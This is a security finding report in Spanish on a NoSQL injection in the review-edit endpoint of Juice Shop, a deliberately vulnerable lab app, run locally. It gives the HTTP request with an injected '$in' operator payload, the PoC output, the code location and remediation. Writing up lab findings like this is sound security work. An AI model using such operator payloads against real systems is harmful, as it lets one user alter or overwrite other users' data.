---
type: finding
target: juice-shop
slug: 10-nosqli-reviews
class: nosql-injection
owasp: A03:2021 Injection
challenge: NoSQL Manipulation
severity: Medium
status: valid
created: 2026-12-22
---

# Inyección NoSQL en la edición de reseñas

## Resumen
El campo `id` llega sin validar a `update({ _id: id }, ..., { multi: true })`. Si se envía un objeto operador, el filtro abarca varias reseñas.

## Ubicación
- **Endpoint:** `PATCH /rest/products/reviews`
- **Parámetro / campo:** id
- **Precondición:** cualquier cuenta de cliente

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/10-nosqli-reviews.sh
```

Petición clave:
```http
PATCH /rest/products/reviews HTTP/1.1
Host: localhost:3000
Authorization: Bearer <token de A>
Content-Type: application/json

{"id":{"$in":["<reseña 1>","<reseña 2>"]},"message":"..."}
```

**Payload:**
```text
{"$in":["<reseña 1>","<reseña 2>"]}
```

## Evidencia
Salida real de la PoC (`evidencia/10-nosqli-reviews.txt`):
```text
CONTROL id normal          -> modified=1
ATAQUE  id={"$in":[a,b]}   -> modified=2
RETO NoSQL Manipulation: RESUELTO
```
- **Caido:** petición 457, registrada en la pestaña Findings.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-10"`.

## Impacto
Modificación de varias reseñas en una petición. Según el código (`routes/updateProductReviews.ts:18-20`, `multi: true`), un operador más amplio afectaría a toda la colección; no se probó, para no alterar datos ajenos.

## Qué no funciona
- Con un `id` normal se modifica una sola reseña (control).
- La PoC actúa solo sobre dos reseñas creadas por ella misma.
- No uses `{"$ne": ...}`: sobrescribiría todas las reseñas del laboratorio.

## Por qué funciona
En NoSQL no hay comillas que cerrar: la inyección consiste en cambiar el **tipo** del dato, un objeto donde se esperaba texto.

## Remediación
Exigir que `id` sea texto, comprobar la autoría y quitar `multi: true`.

## Validación
VERDICT: VALID
SEVERITY: Medium
CONFIDENCE: high
REASONING: Reproducido por el revisor con peticiones propias y control negativo.
